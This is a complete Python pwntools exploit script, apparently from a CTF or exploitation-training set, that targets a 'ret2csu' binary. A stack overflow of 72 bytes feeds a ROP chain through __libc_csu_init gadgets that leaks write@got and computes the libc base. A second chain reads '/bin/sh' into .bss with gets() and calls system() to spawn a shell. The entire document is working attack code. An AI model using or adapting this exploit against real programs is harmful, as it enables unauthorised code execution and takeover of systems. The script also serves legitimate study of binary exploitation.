#!/usr/bin/env python3
"""ret2csu: use the __libc_csu_init-style gadgets to call write(), then system."""

from pwn import ELF, p64, u64
from common import LIBC64, prove, start

e, p = start("ret2csu", bits=64)
libc = ELF(str(LIBC64), checksec=False)
s = e.symbols

# Stage 1: write(1, write@got, 8), then return to main.
stage1 = b"A" * 72
stage1 += p64(s["csu_pop"])
stage1 += p64(0) + p64(1) + p64(1) + p64(e.got["write"]) + p64(8) + p64(e.got["write"])
stage1 += p64(s["csu_call"]) + p64(0) * 7 + p64(s["main"])
p.sendline(stage1)
leak = p.recvn(8, timeout=3)
libc_base = u64(leak) - libc.symbols["write"]
system = libc_base + libc.symbols["system"]
print(f"[*] write leak = {leak.hex()}  libc_base = {libc_base:#x}  system = {system:#x}")

# Stage 2: gets(bss, "/bin/sh"), then system(bss).
bss = s["bss"]
stage2 = b"A" * 72
stage2 += p64(s["pop_rdi_ret"]) + p64(bss)
stage2 += p64(e.plt["gets"])
stage2 += p64(s["pop_rdi_ret"]) + p64(bss)
stage2 += p64(system)
p.sendline(stage2)
p.sendline(b"/bin/sh")
prove(p)
